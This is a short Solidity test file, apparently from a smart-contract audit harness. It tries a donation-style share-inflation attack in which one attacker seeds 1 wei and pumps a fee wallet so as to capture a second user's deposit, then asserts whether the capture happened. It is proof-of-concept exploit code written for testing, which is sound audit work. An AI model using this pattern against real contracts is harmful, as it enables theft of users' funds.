// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9103_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attackerA = address(0xA11CE);
        address attackerB = address(0xB0B);

        _attacker(attackerA);
        _attacker(attackerB);
        _victim(attackerB);
        _protocol(address(blueprint));

        // Setup: enable token as payment, set create-agent cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Fund both accounts
        mockToken.mint(attackerA, 1000e18);
        mockToken.mint(attackerB, 1000e18);

        // Attacker A: seed 1 wei, then inflate fee wallet via direct transfer
        vm.startPrank(attackerA);
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(mockToken), 1);
        mockToken.transfer(blueprint.feeCollectionWalletAddress(), 500e18);
        vm.stopPrank();

        // Attacker B: deposit 100e18
        vm.startPrank(attackerB);
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(mockToken), 100e18);
        vm.stopPrank();

        // Claim: A's 1 share should now be backed by the whole pool (including B's deposit)
        uint256 aBalance = blueprint.userTopUpMp(attackerA, address(mockToken));
        assertGt(aBalance, 1, "A did not capture B's deposit - per-user accounting, not pooled shares");
    }
}
